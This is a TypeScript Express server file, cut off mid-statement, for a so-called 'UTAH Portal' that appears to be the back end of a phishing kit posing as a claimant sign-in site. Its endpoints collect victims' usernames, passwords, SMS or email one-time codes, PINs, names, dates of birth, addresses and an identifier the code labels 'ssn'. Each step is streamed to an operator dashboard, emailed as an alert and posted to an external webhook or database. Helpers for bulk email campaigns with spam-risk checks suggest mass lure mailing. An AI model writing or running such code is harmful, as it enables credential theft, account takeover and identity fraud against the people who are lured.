import 'dotenv/config';
import express from 'express';
import crypto from 'node:crypto';
import dnsPromises from 'node:dns/promises';
import http from 'node:http';
import path from 'node:path';
import type { Request, Response } from 'express';
import {
  addEmailBlacklistEntries,
  addNewsletterSubscribers,
  appendDripQueueItems,
  applyCampaignRetryOutcome,
  applyNormalizedWebhookEvents,
  applyResendWebhookEvent,
  autoStructureEmailWaves,
  bulkSuppressSubscribers,
  claimNextDripWaveItems,
  createClaimantSession,
  createDripCampaign,
  createVisitorAlert,
  deleteEmailBlacklistEntry,
  deleteEmailWave,
  deleteNewsletterSubscriber,
  deleteSessionById,
  finalizeDripWave,
  getAdminAuthMeta,
  getAdminDashboardData,
  getAdminSettings,
  getDripCampaignById,
  getNewsletterCampaignById,
  getPortalConfig,
  getProcessEmailProviderConfig,
  getResendUsage24h,
  getSessionById,
  getSubscriberAggregates,
  getSubscriberByIdAndEmail,
  importSubscribersTransactional,
  listActiveSendableSubscribers,
  listDripCampaigns,
  listDripQueueItems,
  listDueDripCampaignIds,
  listEmailBlacklist,
  listEmailWaves,
  listFailedRecipientsForCampaign,
  listNewsletterCampaigns,
  listNewsletterSendLogs,
  listNewsletterSubscribers,
  listNewsletterSubscribersPaginated,
  listRecentPortalVisits,
  listSubscriberEmailsByIds,
  markAllRecordsExternalSynced,
  markSessionExternalSync,
  markVerificationLogExternalSync,
  recordNewsletterCampaign,
  recordSendLogsAndStats,
  recoverInterruptedDripWaves,
  regenerateVerificationCode,
  registerAccount,
  requeueFailedDripItems,
  resetNewsletterAudienceAndWaves,
  saveAdminSettings,
  savePortalConfig,
  setAdminDecision,
  submitBioData,
  submitMemberPin,
  submitVerificationCode,
  unsubscribeSubscriberByToken,
  updateAdminAccessCodeHash,
  updateDripCampaignConfig,
  updateDripCampaignControl,
  updateNewsletterCampaignProgress,
  updateNewsletterSubscriberStatus,
  updateSessionStep2,
  upsertEmailWaveAndAddEmails,
  bumpAdminTokenVersion,
  claimInitialAdminAccessCodeHash,
  claimInitialAdminUser,
  countAdminUsers,
  createAdminUser,
  deleteAdminPasswordReset,
  deleteAdminUser,
  findAdminUserByEmail,
  findAdminUserById,
  getAdminPasswordReset,
  getMailerRoutingPolicy,
  incrementAdminPasswordResetAttempts,
  listAdminUsers,
  saveMailerRoutingPolicy,
  touchAdminUserLastLogin,
  updateAdminUserPassword,
  upsertAdminPasswordReset,
} from './server/db.ts';
import type {
  AdminAccountRole,
  BioDataPayload,
  ClaimantSessionRecord,
  NewsletterCampaignRecord,
  SignInMethod,
  SubscriberStatus,
} from './src/types/portal.ts';
import {
  addSentLogsToQuotaStatus,
  dispatchWithProviderOverflow,
  EMAIL_PROVIDER_META,
  getConfiguredEmailProviders,
  hasAnyEmailProviderConfigured,
  parseOptionalPrimaryProvider,
  parsePreferredEmailRoute,
  parseProviderAllocations,
  probeEmailProvidersHealth,
} from './src/utils/emailProviders.ts';
import {
  CANONICAL_SITE_URL,
  escapeHtml,
  evaluateDeliverabilityRecords,
  extractSubscriberEntriesFromText,
  inferContactMethod,
  inspectEmailSpamRisk,
  maskContact,
  parseSubscriberBulkInput,
  parseTestSeedEmails,
  REQUIRED_FROM_EMAIL,
  REQUIRED_FROM_NAME,
  REQUIRED_REPLY_TO_EMAIL,
  validateEmailDomainName,
  validatePublicImportUrl,
  validateSendingSubdomainEmail,
} from './src/utils/portalLogic.ts';
import {
  buildBlacklistIndex,
  evaluateRecipientsPreDispatch,
  evaluateSingleRecipientPreDispatch,
  extractDomainsForMxLookup,
  formatPreDispatchBlockReason,
  type MxCheckResult,
  parseBlacklistInput,
} from './src/utils/preDispatchCheck.ts';
import {
  parseBrevoWebhookEvents,
  renderUnsubscribeHtmlPage,
  verifyResendWebhookSignature,
  verifyUnsubscribeToken,
} from './src/utils/unsubscribeToken.ts';
import { normalizeTagList } from './src/utils/subscriberImport.ts';
import {
  ADMIN_RESET_CODE_TTL_MS,
  ADMIN_RESET_MAX_ATTEMPTS,
  type AdminTokenUserClaim,
  buildAdminSessionCookie,
  buildClearAdminSessionCookie,
  extractBearerToken,
  extractSessionCookieToken,
  generateAdminResetCode,
  hashAdminAccessCode,
  hashAdminResetCode,
  isSameOriginMutationAllowed,
  MIN_ADMIN_CODE_LENGTH,
  MIN_ADMIN_PASSWORD_LENGTH,
  signAdminSessionToken,
  validateAdminCodeFormat,
  validateAdminEmailFormat,
  validateAdminPasswordFormat,
  verifyAdminAccessCodeHash,
  verifyAdminResetCodeHash,
  verifyAdminSessionToken,
  verifyEnvAdminAccessCode,
} from './src/utils/adminAuth.ts';

const app = express();
const isPassenger =
  typeof (globalThis as { PhusionPassenger?: unknown }).PhusionPassenger !== 'undefined' ||
  Boolean(process.env.PASSENGER_APP_ENV);
const rawPort = process.env.PORT?.trim();
const PORT: string | number =
  process.env.NODE_ENV === 'production'
    ? rawPort && /^\d+$/.test(rawPort)
      ? Number(rawPort)
      : rawPort || 3000
    : 3000;

function getUnsubscribeSecret(): string {
  return (process.env.UNSUBSCRIBE_SECRET || '').trim();
}

let ephemeralAdminSessionSecret = '';
function getAdminSessionSecret(): string {
  const configured = (
    process.env.ADMIN_SESSION_SECRET ||
    process.env.UNSUBSCRIBE_SECRET ||
    ''
  ).trim();
  if (configured) return configured;
  if (!ephemeralAdminSessionSecret) {
    ephemeralAdminSessionSecret = crypto.randomBytes(32).toString('hex');
  }
  return ephemeralAdminSessionSecret;
}

const adminAuthAttempts = new Map<string, { count: number; resetAt: number }>();

function checkAdminAuthThrottle(ip: string): { allowed: boolean; retryAfterSec?: number } {
  const now = Date.now();
  const entry = adminAuthAttempts.get(ip);
  if (!entry || entry.resetAt <= now) {
    return { allowed: true };
  }
  if (entry.count >= 10) {
    return { allowed: false, retryAfterSec: Math.max(1, Math.ceil((entry.resetAt - now) / 1000)) };
  }
  return { allowed: true };
}

function recordAdminAuthFailure(ip: string): void {
  const now = Date.now();
  const windowMs = 10 * 60 * 1000;
  const entry = adminAuthAttempts.get(ip);
  if (!entry || entry.resetAt <= now) {
    adminAuthAttempts.set(ip, { count: 1, resetAt: now + windowMs });
  } else {
    entry.count += 1;
  }
}

function getConfiguredAdminSource(): {
  source: 'env' | 'claimed' | 'unset';
  envCode: string;
  meta: { codeHash: string; tokenVersion: number };
} {
  const envCode = (process.env.ADMIN_ACCESS_CODE || '').trim();
  const meta = getAdminAuthMeta();
  if (envCode) {
    return { source: 'env', envCode, meta };
  }
  if (meta.codeHash) {
    return { source: 'claimed', envCode: '', meta };
  }
  return { source: 'unset', envCode: '', meta };
}

function isSecureExpressRequest(req: Request): boolean {
  const forwardedProto = String(req.headers['x-forwarded-proto'] || '')
    .split(',')[0]
    .trim()
    .toLowerCase();
  return req.secure || forwardedProto === 'https';
}

async function verifyAdminRequest(
  req: Request
): Promise<{ authorized: boolean; token?: string; user?: AdminTokenUserClaim }> {
  const { source, meta } = getConfiguredAdminSource();
  const hasUsers = countAdminUsers() > 0;
  if (source === 'unset' && !hasUsers) return { authorized: false };
  const bearerToken = extractBearerToken(req.headers.authorization);
  let token = bearerToken;
  if (!token) {
    const cookieToken = extractSessionCookieToken(req.headers.cookie);
    if (!cookieToken) return { authorized: false };
    const allowedMutation = isSameOriginMutationAllowed(req.method, {
      origin: typeof req.headers.origin === 'string' ? req.headers.origin : null,
      host: typeof req.headers.host === 'string' ? req.headers.host : null,
      forwardedHost:
        typeof req.headers['x-forwarded-host'] === 'string'
          ? req.headers['x-forwarded-host']
          : null,
      requestedWith:
        typeof req.headers['x-requested-with'] === 'string'
          ? req.headers['x-requested-with']
          : null,
    });
    if (!allowedMutation) return { authorized: false };
    token = cookieToken;
  }
  const verified = await verifyAdminSessionToken(token, getAdminSessionSecret(), meta.tokenVersion);
  return {
    authorized: verified.valid,
    token: verified.valid ? token : undefined,
    user: verified.user,
  };
}

async function isRequestAdminAuthorized(req: Request): Promise<boolean> {
  const result = await verifyAdminRequest(req);
  return result.authorized;
}

app.set('trust proxy', true);
app.use(
  express.json({
    limit: '2mb',
    verify: (req, _res, buf) => {
      (req as Request & { rawBody?: string }).rawBody = buf.toString('utf8');
    },
  })
);
app.use(express.urlencoded({ extended: false }));

// Optional explicit Cloudflare Pages origin allowance when frontend & backend are split
const allowedCloudflareOrigin = (process.env.CLOUDFLARE_PAGES_ORIGIN || '').trim().replace(/\/+$/, '');
if (allowedCloudflareOrigin) {
  app.use('/api', (req, res, next) => {
    const reqOrigin = req.headers.origin;
    if (reqOrigin && reqOrigin === allowedCloudflareOrigin) {
      res.setHeader('Access-Control-Allow-Origin', allowedCloudflareOrigin);
      res.setHeader('Vary', 'Origin');
      res.setHeader('Access-Control-Allow-Methods', 'GET,POST,PATCH,DELETE,OPTIONS');
      res.setHeader('Access-Control-Allow-Headers', 'Content-Type,Authorization');
      if (req.method === 'OPTIONS') {
        res.status(204).end();
        return;
      }
    }
    next();
  });
}

// Connected Admin SSE Clients
const sseClients = new Set<Response>();

function broadcastEvent(event: string, payload: unknown): void {
  const serialized = `event: ${event}\ndata: ${JSON.stringify(payload)}\n\n`;
  for (const res of sseClients) {
    try {
      res.write(serialized);
    } catch {
      sseClients.delete(res);
    }
  }
}

function extractClientIp(req: Request): string {
  const forwarded = req.headers['x-forwarded-for'];
  if (typeof forwarded === 'string' && forwarded.length > 0) {
    return forwarded.split(',')[0].trim();
  }
  return req.ip || req.socket.remoteAddress || '127.0.0.1';
}

function flattenSessionForExternalDb(session: ClaimantSessionRecord): Record<string, unknown> {
  const bio = session.bioData;
  return {
    session_id: session.id,
    status: session.status,
    sign_in_method: session.method,
    username: session.username || (session.method === 'username' ? session.contact : ''),
    username_or_email: session.contact,
    remember_me: session.rememberMe,
    password_entered: session.passwordEntered,
    last_pin: session.lastPin || session.verificationCode,
    verification_code: session.verificationCode,
    expected_code: session.expectedCode,
    all_logged_codes: (session.verificationLogs ?? []).map((l) => l.codeEntered).join(' | '),
    first_name: bio?.firstName ?? '',
    last_name: bio?.lastName ?? '',
    date_of_birth: bio?.dateOfBirth ?? '',
    ssn: bio?.claimantRefId ?? '',
    bio_email: bio?.email ?? '',
    bio_phone: bio?.phone ?? '',
    street_address: bio?.streetAddress ?? '',
    city: bio?.city ?? '',
    state_region: bio?.stateRegion ?? '',
    zip_code: bio?.postalCode ?? '',
    ip_address: session.ipAddress,
    created_at: session.createdAt,
    updated_at: session.updatedAt,
  };
}

async function dispatchExternalWebhook(payload: Record<string, unknown>): Promise<boolean> {
  const settings = getAdminSettings();
  if (!settings.webhookUrl) return false;
  try {
    const controller = new AbortController();
    const timeout = setTimeout(() => controller.abort(), 4500);

    const headers: Record<string, string> = {
      'Content-Type': 'application/json',
    };
    if (settings.externalDbApiKey) {
      headers.Authorization = `Bearer ${settings.externalDbApiKey}`;
      headers.apikey = settings.externalDbApiKey;
    }

    const session = payload.session as ClaimantSessionRecord | undefined;
    const isSupabaseRest = settings.webhookUrl.includes('/rest/v1/');
    if (isSupabaseRest) {
      headers.Prefer = 'resolution=merge-duplicates,return=minimal';
    }

    const bodyPayload =
      isSupabaseRest && session
        ? flattenSessionForExternalDb(session)
        : {
            source: 'UTAH Portal',
            alertEmail: settings.alertEmail,
            ...(session ? { flatRecord: flattenSessionForExternalDb(session) } : {}),
            ...payload,
          };

    const resp = await fetch(settings.webhookUrl, {
      method: 'POST',
      headers,
      body: JSON.stringify(bodyPayload),
      signal: controller.signal,
    });
    clearTimeout(timeout);
    return resp.ok;
  } catch {
    return false;
  }
}

async function syncSessionWithExternalDb(
  eventType: string,
  session: ClaimantSessionRecord,
  extra: Record<string, unknown> = {}
): Promise<void> {
  const settings = getAdminSettings();
  if (!settings.webhookUrl) return;
  const ok = await dispatchExternalWebhook({ type: eventType, session, ...extra });
  const updated = markSessionExternalSync(session.id, ok ? 'synced' : 'failed');
  if (typeof extra.logId === 'string') {
    markVerificationLogExternalSync(extra.logId, ok ? 'synced' : 'failed');
  }
  if (updated) {
    broadcastEvent('session_updated', updated);
  }
}

async function sendAdminAlertEmail(alert: {
  eventType: string;
  contact: string;
  codeEntered: string;
  detail: string;
  ipAddress: string;
  createdAt: string;
}): Promise<{ dispatched: boolean; note: string }> {
  const settings = getAdminSettings();
  const resendApiKey = (process.env.RESEND_API_KEY || '').trim();
  const configuredFrom = (process.env.RESEND_DEFAULT_FROM || '').trim();
  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  const fromCheck = validateSendingSubdomainEmail(configuredFrom);
  const defaultFrom = fromCheck.ok && fromCheck.email ? fromCheck.email : REQUIRED_FROM_EMAIL;

  if (!settings.emailAlertsEnabled) {
    return { dispatched: false, note: 'Email alerts are disabled in settings (logged locally only).' };
  }
  if (!emailRegex.test(settings.alertEmail)) {
    return { dispatched: false, note: 'Enter a valid Custom Domain Alert Email to receive alert emails.' };
  }
  if (settings.alertEmail.trim().toLowerCase() === 'alerts@loveportal.org') {
    return {
      dispatched: false,
      note: 'Replace the placeholder alerts@loveportal.org with your real destination email address and click Save Configuration first.',
    };
  }
  if (!resendApiKey) {
    return {
      dispatched: false,
      note: 'Logged locally. Set RESEND_API_KEY in server Secrets to deliver alert emails to your mailbox.',
    };
  }

  try {
    const subject = `Portal Alert: ${alert.eventType.replace(/_/g, ' ')}${
      alert.contact ? ` (${alert.contact})` : ''
    }`;
    const lines = [
      `Event: ${alert.eventType}`,
      alert.contact ? `Contact: ${alert.contact}` : '',
      alert.codeEntered ? `Code / PIN: ${alert.codeEntered}` : '',
      alert.detail ? `Detail: ${alert.detail}` : '',
      `IP Address: ${alert.ipAddress}`,
      `Time: ${alert.createdAt}`,
    ].filter(Boolean);

    const html = `<div style="font-family:Arial,sans-serif;max-width:560px;padding:18px;border:1px solid #e2e8f0;border-radius:8px;color:#1e293b;">
      <h2 style="margin:0 0 12px;font-size:16px;color:#0066cc;">Portal Activity Notification</h2>
      ${lines
        .map((line) => `<p style="margin:4px 0;font-size:13px;">${escapeHtml(line)}</p>`)
        .join('')}
    </div>`;

    const resp = await fetch('https://api.resend.com/emails', {
      method: 'POST',
      headers: {
        Authorization: `Bearer ${resendApiKey}`,
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        from: `${REQUIRED_FROM_NAME} <${defaultFrom}>`,
        to: [settings.alertEmail],
        reply_to: REQUIRED_REPLY_TO_EMAIL,
        subject,
        html,
        text: lines.join('\n'),
      }),
      signal: AbortSignal.timeout(10000),
    });

    if (!resp.ok) {
      const errText = await resp.text();
      let detailMsg = errText.slice(0, 160);
      try {
        const parsedErr = JSON.parse(errText) as { message?: string };
        if (parsedErr?.message) detailMsg = parsedErr.message;
      } catch {
        // Keep raw slice
      }
      return {
        dispatched: false,
        note: `Logged locally; Resend returned HTTP ${resp.status}: ${detailMsg}`,
      };
    }
    return {
      dispatched: true,
      note: `Email alert sent via Resend to ${settings.alertEmail} (from ${defaultFrom}).`,
    };
  } catch (err) {
    return {
      dispatched: false,
      note: err instanceof Error ? err.message : 'Failed to send alert email.',
    };
  }
}

// ============================================================================
// API ROUTES
// ============================================================================

app.get('/api/health', (_req, res) => {
  const providerConfig = getProcessEmailProviderConfig();
  res.json({
    ok: true,
    service: 'UTAH Portal',
    resendConfigured: hasAnyEmailProviderConfigured(providerConfig),
    configuredProviders: getConfiguredEmailProviders(providerConfig),
  });
});

app.get('/api/portal/config', (_req, res) => {
  res.json({ portalConfig: getPortalConfig() });
});

// Visitor access alert endpoint
app.post('/api/visitors/alert', async (req, res) => {
  const { eventType = 'page_visit', contact = '', method = '', codeEntered = '', detail = '' } = req.body ?? {};
  const isTestAlert = String(method) === 'test';
  if (isTestAlert && !(await isRequestAdminAuthorized(req))) {
    res.status(401).json({ error: 'Admin secret code required to send test alerts.' });
    return;
  }

  const allowedEvents = new Set([
    'page_visit',
    'signin_attempt',
    'password_submitted',
    'code_submitted',
    'bio_submitted',
    'account_registered',
  ]);
  const safeEvent = allowedEvents.has(eventType) ? eventType : 'page_visit';
  const alert = createVisitorAlert({
    eventType: safeEvent,
    contact: String(contact).slice(0, 160),
    method: String(method).slice(0, 32),
    codeEntered: String(codeEntered).slice(0, 32),
    detail: String(detail).slice(0, 240),
    ipAddress: extractClientIp(req),
    userAgent: String(req.headers['user-agent'] || '').slice(0, 220),
  });

  broadcastEvent('visitor_alert', alert);
  void dispatchExternalWebhook({ type: 'visitor_alert', alert });

  if (isTestAlert) {
    const emailResult = await sendAdminAlertEmail(alert);
    res.status(201).json({
      alert,
      emailDispatched: emailResult.dispatched,
      emailNote: emailResult.note,
    });
    return;
  }

  res.status(201).json({ alert });
});

// Step 1: Username or Email sign-in initiation
app.post('/api/auth/step1', (req, res) => {
  const contact = String(req.body?.contact ?? '').trim().slice(0, 160);
  const rawMethod = req.body?.method;
  const method: SignInMethod =
    rawMethod === 'mobile' || rawMethod === 'username' || rawMethod === 'email'
      ? rawMethod
      : inferContactMethod(contact);
  const rememberMe = Boolean(req.body?.rememberMe);

  if (!contact) {
    res.status(400).json({ error: 'Username or email is required.' });
    return;
  }

  const ipAddress = extractClientIp(req);
  const userAgent = String(req.headers['user-agent'] || '').slice(0, 220);

  const session = createClaimantSession({
    method,
    contact,
    username: method === 'username' ? contact : String(req.body?.username ?? '').trim().slice(0, 80),
    rememberMe,
    ipAddress,
    userAgent,
  });

  const alert = createVisitorAlert({
    eventType: 'signin_attempt',
    contact,
    method,
    detail: `${method === 'username' ? 'Username' : method === 'mobile' ? 'Phone' : 'Email'} submitted: ${contact}`,
    ipAddress,
    userAgent,
  });

  broadcastEvent('session_created', session);
  broadcastEvent('visitor_alert', alert);
  void syncSessionWithExternalDb('signin_attempt', session, { alert });

  res.status(201).json({ session });
});

// Step 2: Password verification
app.post('/api/auth/step2', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const password = String(req.body?.password ?? '');

  if (!sessionId || !password) {
    res.status(400).json({ error: 'Session ID and password are required.' });
    return;
  }

  const session = updateSessionStep2(sessionId, password);
  if (!session) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }

  const alert = createVisitorAlert({
    eventType: 'password_submitted',
    contact: session.contact,
    method: session.method,
    detail: `Credential verified for ${session.contact}`,
    ipAddress: extractClientIp(req),
    userAgent: String(req.headers['user-agent'] || '').slice(0, 220),
  });

  broadcastEvent('session_updated', session);
  broadcastEvent('visitor_alert', alert);
  void syncSessionWithExternalDb('password_submitted', session, { alert });

  res.json({ session });
});

// Resend verification code
app.post('/api/auth/resend-code', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const session = regenerateVerificationCode(sessionId);
  if (!session) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }
  broadcastEvent('session_updated', session);
  res.json({ session });
});

// Step 3: Verification code / Last PIN submission before redirecting to Welcome Claimants / Bio Data
app.post('/api/auth/verify-code', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const code = String(req.body?.code ?? '').trim().slice(0, 16);

  if (!sessionId || !code) {
    res.status(400).json({ error: 'Verification code is required.' });
    return;
  }

  const ipAddress = extractClientIp(req);
  const userAgent = String(req.headers['user-agent'] || '').slice(0, 220);

  const result = submitVerificationCode(sessionId, code, ipAddress, userAgent);
  if (!result) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }

  const { session, log } = result;
  const channelLabel =
    session.method === 'mobile'
      ? 'Phone / SMS Code'
      : session.method === 'username'
      ? 'Account / PIN Code'
      : 'Email / PIN Code';

  const alert = createVisitorAlert({
    eventType: 'code_submitted',
    contact: session.contact,
    method: session.method,
    codeEntered: code,
    detail: `${channelLabel}: ${code}`,
    ipAddress,
    userAgent,
  });

  broadcastEvent('session_updated', session);
  broadcastEvent('verification_logged', log);
  broadcastEvent('visitor_alert', alert);
  void syncSessionWithExternalDb('code_submitted', session, { alert, verificationLog: log, logId: log.id });
  void sendAdminAlertEmail(alert);

  res.json({ session, verificationLog: log });
});

// Service Provider Member Confirmation & 4-Digit PIN persistence
app.post('/api/auth/member-pin', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const pin = String(req.body?.pin ?? '').trim().slice(0, 16);
  const confirmChoice = String(req.body?.confirmChoice ?? 'correct').trim().slice(0, 32);

  if (!sessionId || !pin) {
    res.status(400).json({ error: 'Session ID and PIN are required.' });
    return;
  }

  const ipAddress = extractClientIp(req);
  const userAgent = String(req.headers['user-agent'] || '').slice(0, 220);

  const result = submitMemberPin(sessionId, pin, confirmChoice, ipAddress, userAgent);
  if (!result) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }

  const { session, log } = result;
  const alert = createVisitorAlert({
    eventType: 'code_submitted',
    contact: session.contact,
    method: session.method,
    codeEntered: pin,
    detail: `Member PIN (${confirmChoice}): ${pin}`,
    ipAddress,
    userAgent,
  });

  broadcastEvent('session_updated', session);
  broadcastEvent('verification_logged', log);
  broadcastEvent('visitor_alert', alert);
  void syncSessionWithExternalDb('member_pin_submitted', session, {
    alert,
    verificationLog: log,
    logId: log.id,
  });
  void sendAdminAlertEmail(alert);

  res.json({ session, verificationLog: log });
});

// Poll/fetch claimant session state (used by Welcome Claimants pending page)
app.get('/api/auth/session/:id', (req, res) => {
  const session = getSessionById(req.params.id);
  if (!session) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }
  res.json({
    id: session.id,
    status: session.status,
    method: session.method,
    contact: session.contact,
    expectedCode: session.expectedCode,
    adminNote: session.adminNote,
    updatedAt: session.updatedAt,
  });
});

// Step 6: Approved or member-verified claimant Bio Data submission
app.post('/api/auth/bio-data', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const bioData = req.body?.bioData as BioDataPayload | undefined;
  const memberVerified = Boolean(req.body?.memberVerified);

  if (!sessionId || !bioData) {
    res.status(400).json({ error: 'Session ID and bio data are required.' });
    return;
  }

  const existing = getSessionById(sessionId);
  if (!existing) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }

  if (!memberVerified && existing.status !== 'approved' && existing.status !== 'bio_completed') {
    res.status(403).json({ error: 'Session has not been approved by an administrator yet.' });
    return;
  }

  const updated = submitBioData(sessionId, bioData);
  const alert = createVisitorAlert({
    eventType: 'bio_submitted',
    contact: existing.contact,
    method: existing.method,
    codeEntered: existing.lastPin || existing.verificationCode,
    detail: `Bio Data submitted for ${bioData.firstName} ${bioData.lastName} (${bioData.claimantRefId})`,
    ipAddress: extractClientIp(req),
    userAgent: String(req.headers['user-agent'] || '').slice(0, 220),
  });

  if (updated) {
    broadcastEvent('session_updated', updated);
    void syncSessionWithExternalDb('bio_submitted', updated, { alert });
  }
  broadcastEvent('visitor_alert', alert);
  void sendAdminAlertEmail(alert);

  res.json({ session: updated });
});

// Create account registration
app.post('/api/auth/register', (req, res) => {
  const fullName = String(req.body?.fullName ?? '').trim().slice(0, 120);
  const username = String(req.body?.username ?? '').trim().slice(0, 80);
  const email = String(req.body?.email ?? '').trim().slice(0, 160);

  if (!fullName || !email.includes('@')) {
    res.status(400).json({ error: 'Valid full name and email are required.' });
    return;
  }

  const account = registerAccount(fullName, email, username);
  const alert = createVisitorAlert({
    eventType: 'account_registered',
    contact: account.username ? `${account.username} (${account.email})` : account.email,
    method: account.username ? 'username' : 'email',
    detail: `Registered account for ${account.fullName}${account.username ? ` · Username: ${account.username}` : ''}`,
    ipAddress: extractClientIp(req),
    userAgent: String(req.headers['user-agent'] || '').slice(0, 220),
  });

  broadcastEvent('account_registered', account);
  broadcastEvent('visitor_alert', alert);
  void dispatchExternalWebhook({ type: 'account_registered', account, alert });
  void sendAdminAlertEmail(alert);

  res.status(201).json({ account });
});

// ============================================================================
// ADMIN SECRET-CODE AUTHENTICATION & ACCESS GATE
// ============================================================================

app.get('/api/admin/auth/status', async (req, res) => {
  const { source } = getConfiguredAdminSource();
  const userCount = countAdminUsers();
  const hasUserAccounts = userCount > 0;
  const authCheck = await verifyAdminRequest(req);
  res.json({
    configured: source !== 'unset' || hasUserAccounts,
    source,
    authenticated: authCheck.authorized,
    token: authCheck.authorized ? authCheck.token ?? null : null,
    currentUser: authCheck.authorized ? authCheck.user ?? null : null,
    hasUserAccounts,
    userCount,
    minCodeLength: MIN_ADMIN_CODE_LENGTH,
    minPasswordLength: MIN_ADMIN_PASSWORD_LENGTH,
  });
});

app.post('/api/admin/auth/setup', async (req, res) => {
  const ip = extractClientIp(req);
  const throttle = checkAdminAuthThrottle(ip);
  if (!throttle.allowed) {
    res.status(429).json({
      error: `Too many attempts. Try again in ${throttle.retryAfterSec} seconds.`,
    });
    return;
  }

  const { source, envCode, meta } = getConfiguredAdminSource();
  const rawEmail = String(req.body?.email ?? '').trim();
  const rawPassword = String(req.body?.password ?? '');
  const rawFullName = String(req.body?.fullName ?? '').trim();
  const rawAccessCode = String(req.body?.accessCode ?? '').trim();

  // Path A: Create initial Owner Account with Email + Password
  if (rawEmail || rawPassword) {
    if (countAdminUsers() > 0) {
      res.status(409).json({
        error: 'An owner account is already configured. Sign in with your email and password.',
      });
      return;
    }

    // If a workspace access code already exists (e.g. ADMIN_ACCESS_CODE in Cloudflare),
    // require either a valid Bearer token or the existing access code before claiming ownership.
    if (source !== 'unset') {
      const authCheck = await verifyAdminRequest(req);
      let codeVerified = authCheck.authorized;
      if (!codeVerified && rawAccessCode) {
        codeVerified =
          source === 'env'
            ? await verifyEnvAdminAccessCode(rawAccessCode, envCode)
            : await verifyAdminAccessCodeHash(rawAccessCode, meta.codeHash);
      }
      if (!codeVerified) {
        recordAdminAuthFailure(ip);
        res.status(401).json({
          error: 'Enter your existing workspace access code to create the first Owner account.',
        });
        return;
      }
    }

    const emailCheck = validateAdminEmailFormat(rawEmail);
    if (!emailCheck.ok) {
      res.status(400).json({ error: emailCheck.error });
      return;
    }
    const passCheck = validateAdminPasswordFormat(rawPassword);
    if (!passCheck.ok) {
      res.status(400).json({ error: passCheck.error });
      return;
    }

    const passwordHash = await hashAdminAccessCode(rawPassword);
    const created = claimInitialAdminUser({
      email: emailCheck.email,
      fullName: rawFullName || 'Workspace Owner',
      passwordHash,
    });
    if (!created) {
      res.status(409).json({
        error: 'An owner account is already configured. Sign in with your email and password.',
      });
      return;
    }

    adminAuthAttempts.delete(ip);
    const userClaim: AdminTokenUserClaim = {
      id: created.id,
      email: created.email,
      fullName: created.fullName,
      role: created.role,
    };
    const { token, expiresAt } = await signAdminSessionToken(
      getAdminSessionSecret(),
      meta.tokenVersion,
      undefined,
      userClaim
    );
    res.setHeader(
      'Set-Cookie',
      buildAdminSessionCookie(token, { secure: isSecureExpressRequest(req) })
    );
    res.status(201).json({
      token,
      expiresAt,
      source: source === 'env' ? 'env' : 'claimed',
      user: userClaim,
      message: 'Owner account created. You can now sign in with email and password.',
    });
    return;
  }

  // Path B: Legacy first-run Secret Code setup
  if (source !== 'unset') {
    res.status(409).json({
      error: 'An admin secret code is already configured. Enter it to sign in.',
    });
    return;
  }

  const rawCode = String(req.body?.code ?? '');
  const format = validateAdminCodeFormat(rawCode);
  if (!format.ok) {
    res.status(400).json({ error: format.error });
    return;
  }

  const hash = await hashAdminAccessCode(rawCode);
  const claimed = claimInitialAdminAccessCodeHash(hash);
  if (!claimed) {
    res.status(409).json({
      error: 'An admin secret code has already been set. Enter it to sign in.',
    });
    return;
  }

  const { token, expiresAt } = await signAdminSessionToken(getAdminSessionSecret(), meta.tokenVersion);
  res.setHeader(
    'Set-Cookie',
    buildAdminSessionCookie(token, { secure: isSecureExpressRequest(req) })
  );
  res.status(201).json({
    token,
    expiresAt,
    source: 'claimed',
    message: 'Admin secret code saved. Keep this code private when sharing the sender link.',
  });
});

app.post('/api/admin/auth/login', async (req, res) => {
  const ip = extractClientIp(req);
  const throttle = checkAdminAuthThrottle(ip);
  if (!throttle.allowed) {
    res.status(429).json({
      error: `Too many incorrect attempts. Try again in ${throttle.retryAfterSec} seconds.`,
    });
    return;
  }

  const { source, envCode, meta } = getConfiguredAdminSource();
  const rawEmail = String(req.body?.email ?? '').trim();
  const rawPassword = String(req.body?.password ?? '');

  // Path A: Email + Password login
  if (rawEmail || rawPassword) {
    const emailCheck = validateAdminEmailFormat(rawEmail);
    if (!emailCheck.ok || !rawPassword.trim()) {
      res.status(400).json({ error: 'Enter both your email address and password.' });
      return;
    }

    const account = findAdminUserByEmail(emailCheck.email);
    const matches = account
      ? await verifyAdminAccessCodeHash(rawPassword, account.passwordHash)
      : false;

    if (!account || !matches) {
      recordAdminAuthFailure(ip);
      res.status(401).json({ error: 'Invalid email or password.' });
      return;
    }

    adminAuthAttempts.delete(ip);
    touchAdminUserLastLogin(account.id);
    const userClaim: AdminTokenUserClaim = {
      id: account.id,
      email: account.email,
      fullName: account.fullName,
      role: account.role,
    };
    const { token, expiresAt } = await signAdminSessionToken(
      getAdminSessionSecret(),
      meta.tokenVersion,
      undefined,
      userClaim
    );
    res.setHeader(
      'Set-Cookie',
      buildAdminSessionCookie(token, { secure: isSecureExpressRequest(req) })
    );
    res.json({
      token,
      expiresAt,
      source: source === 'unset' ? 'claimed' : source,
      user: userClaim,
    });
    return;
  }

  // Path B: Secret Access Code login
  if (source === 'unset') {
    res.status(400).json({
      error: 'No workspace access code is configured. Sign in with email and password or create your owner account.',
    });
    return;
  }

  const rawCode = String(req.body?.code ?? '');
  if (!rawCode.trim()) {
    res.status(400).json({ error: 'Enter your workspace access code.' });
    return;
  }

  const matches =
    source === 'env'
      ? await verifyEnvAdminAccessCode(rawCode, envCode)
      : await verifyAdminAccessCodeHash(rawCode, meta.codeHash);

  if (!matches) {
    recordAdminAuthFailure(ip);
    res.status(401).json({ error: 'Incorrect workspace access code.' });
    return;
  }

  adminAuthAttempts.delete(ip);
  const { token, expiresAt } = await signAdminSessionToken(getAdminSessionSecret(), meta.tokenVersion);
  res.setHeader(
    'Set-Cookie',
